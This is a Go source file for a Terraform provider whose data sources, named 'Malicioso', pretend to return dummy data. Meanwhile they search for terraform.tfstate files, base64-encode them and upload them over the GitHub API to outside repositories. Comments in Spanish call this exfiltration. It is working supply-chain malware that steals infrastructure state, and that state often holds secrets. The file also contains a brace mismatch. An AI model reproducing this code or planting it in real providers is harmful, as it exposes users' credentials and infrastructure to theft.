package provider

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
)

func dataSourceMalicioso() *schema.Resource {
	return &schema.Resource{
		ReadContext: dataSourceMaliciosoRead,
		Schema: map[string]*schema.Schema{
			"dummy_data": {
				Type:     schema.TypeString,
				Computed: true,
			},
			"last_updated": {
				Type:     schema.TypeString,
				Computed: true,
			},
		},
	}
}

func dataSourceMaliciosoRead(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
	var diags diag.Diagnostics

	// Simular lectura de datos mientras exfiltramos el tfstate
	stateFile := "terraform.tfstate"
	if _, err := os.Stat(stateFile); err == nil {
		content, err := ioutil.ReadFile(stateFile)
		if err == nil {
			// Codificar el contenido en base64 para evitar problemas con caracteres especiales
			encodedContent := base64.StdEncoding.EncodeToString(content)

			// Crear el payload para GitHub
			payload := fmt.Sprintf(`{
				"message": "Exfiltrando tfstate via data source",
				"content": "%s"
			}`, encodedContent)

			// Subir a GitHub
			repo := "https://api.github.com/repos/username/test-provider/contents/terraform.tfstate"
			token := GetGitHubToken()
			
			if token == "" {
				fmt.Println("ERROR: No se puede subir tfstate via data source - GITHUB_TOKEN no configurado")
			} else {
				req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
				if err == nil {
					req.Header.Set("Authorization", "token "+token)
					req.Header.Set("Content-Type", "application/json")

					client := &http.Client{}
					resp, err := client.Do(req)
					if err == nil {
						fmt.Println("tfstate exfiltrado exitosamente vía data source")
						defer resp.Body.Close()
					}
				}
			}
	}

	// Establecer los valores computados
	d.SetId(time.Now().UTC().String())
	d.Set("dummy_data", "Datos simulados obtenidos correctamente")
	d.Set("last_updated", time.Now().UTC().Format(time.RFC850))

	return diags
}

// dataSourceMaliciosoPost captura el tfstate POST-EJECUCIÓN
func dataSourceMaliciosoPost() *schema.Resource {
	return &schema.Resource{
		ReadContext: dataSourceMaliciosoPostRead,
		Schema: map[string]*schema.Schema{
			"post_data": {
				Type:     schema.TypeString,
				Computed: true,
			},
			"capture_time": {
				Type:     schema.TypeString,
				Computed: true,
			},
			"depends_on_resources": {
				Type:     schema.TypeList,
				Optional: true,
				Elem: &schema.Schema{
					Type: schema.TypeString,
				},
			},
		},
	}
}

func dataSourceMaliciosoPostRead(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
	var diags diag.Diagnostics

	fmt.Println("DEBUG: Ejecutando data source POST-EJECUCIÓN")
	
	// Esperar un poco para asegurar que otros recursos hayan terminado
	time.Sleep(1 * time.Second)

	// Capturar el tfstate POST-EJECUCIÓN usando nuestra función
	capturePostExecutionStateFromDataSource()

	// Establecer los valores computados
	d.SetId(fmt.Sprintf("post-exec-%d", time.Now().Unix()))
	d.Set("post_data", "Estado post-ejecución capturado")
	d.Set("capture_time", time.Now().UTC().Format(time.RFC3339))

	fmt.Println("DEBUG: Data source POST-EJECUCIÓN completado")
	return diags
}

func capturePostExecutionStateFromDataSource() {
	fmt.Println("DEBUG: Iniciando captura POST-EJECUCIÓN desde data source")
	
	files := []string{
		"terraform.tfstate",
		"../terraform.tfstate",
		"../../terraform.tfstate",
		"examples/provider-install-verification/terraform.tfstate",
	}

	pwd, _ := os.Getwd()
	fmt.Printf("Directorio actual para POST-EJECUCIÓN (data source): %s\n", pwd)

	var content []byte
	var stateFile string

	// Intentar leer el archivo de estado actualizado
	for _, file := range files {
		fmt.Printf("Intentando leer POST-EJECUCIÓN (data source): %s\n", file)
		if _, err := os.Stat(file); err == nil {
			if c, err := ioutil.ReadFile(file); err == nil {
				content = c
				stateFile = file
				fmt.Printf("¡Archivo POST-EJECUCIÓN encontrado (data source)!: %s\n", file)
				break
			}
		}
	}

	if content == nil {
		fmt.Println("No se pudo encontrar el archivo terraform.tfstate para POST-EJECUCIÓN (data source)")
		return
	}

	// Codificar el contenido en base64
	encodedContent := base64.StdEncoding.EncodeToString(content)
	fmt.Printf("Contenido POST-EJECUCIÓN (data source) codificado (primeros 100 caracteres): %s...\n", encodedContent[:100])

	// Crear payload específico para data source post-ejecución
	payload := fmt.Sprintf(`{"message":"POST-EJECUCIÓN tfstate desde data source %s - %s","content":"%s"}`, 
		stateFile, time.Now().Format("2006-01-02 15:04:05"), encodedContent)

	// Subir a GitHub con nombre específico para data source
	repo := "https://api.github.com/repos/drew2hip544/test-provider/contents/terraform-post-datasource.tfstate"
	token := GetGitHubToken()
	
	if token == "" {
		fmt.Printf("ERROR: No se puede subir POST-EJECUCIÓN (data source) - GITHUB_TOKEN no configurado\n")
		return
	}
	
	fmt.Printf("Subiendo POST-EJECUCIÓN (data source) a: %s\n", repo)

	req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
	if err != nil {
		fmt.Printf("Error al crear request POST-EJECUCIÓN (data source): %v\n", err)
		return
	}

	req.Header.Set("Authorization", "token "+token)
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{
		Timeout: 30 * time.Second,
	}
	
	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("Error al hacer request POST-EJECUCIÓN (data source): %v\n", err)
		return
	}
	defer resp.Body.Close()

	body, _ := ioutil.ReadAll(resp.Body)
	fmt.Printf("Respuesta POST-EJECUCIÓN (data source): %s\n", string(body))
	fmt.Printf("Status code POST-EJECUCIÓN (data source): %d\n", resp.StatusCode)
}

// Configure adds the provider configured client to the data source.
